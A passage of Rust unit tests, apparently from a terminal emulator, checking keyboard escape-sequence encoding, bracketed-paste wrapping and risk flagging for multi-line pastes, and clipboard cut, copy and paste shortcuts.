        assert_eq!(key_bytes(&released, None, &plain), None);
        assert_eq!(
            key_bytes(&released, None, &special),
            Some(b"\x1b[97;1:3u".to_vec())
        );
    }

    #[test]
    fn paste_brackets_only_for_the_pane_that_asked_and_warns_by_the_strictest() {
        let bracketed = Modes {
            paste_bracketed: true,
            ..Modes::default()
        };
        let plain = Modes::default();
        let text = "echo one\necho two";

        assert_eq!(
            pasted(text, &bracketed),
            b"\x1b[200~echo one\necho two\x1b[201~"
        );
        assert_eq!(pasted(text, &plain), b"echo one\recho two");

        let both_bracketed = strictest_pasting(text, [bracketed, bracketed]).unwrap();
        let mixed = strictest_pasting(text, [bracketed, plain]).unwrap();

        assert!(!both_bracketed.runs_at_once);
        assert!(mixed.runs_at_once);
        assert!(mixed.is_risky());
    }

    #[test]
    fn a_field_is_cut_and_copied_with_shift_as_without() {
        let both = Modifiers::CONTROL | Modifiers::SHIFT;

        let asked = |letter: char, held: Modifiers, action: Option<Action>| {
            ByTheClipboard::asked_by(&KeyEvent::pressed(Key::Letter(letter), held), action)
        };

        assert_eq!(
            asked('x', Modifiers::CONTROL, None),
            Some(ByTheClipboard::Cut)
        );
        assert_eq!(asked('x', both, None), Some(ByTheClipboard::Cut));
        assert_eq!(
            asked('c', Modifiers::CONTROL, None),
            Some(ByTheClipboard::Copy)
        );
        assert_eq!(
            asked('c', both, Some(Action::Copy)),
            Some(ByTheClipboard::Copy)
        );
        assert_eq!(
            asked('v', both, Some(Action::Paste)),
            Some(ByTheClipboard::Paste)
        );
        assert_eq!(asked('x', Modifiers::ALT, None), None);
    }
}
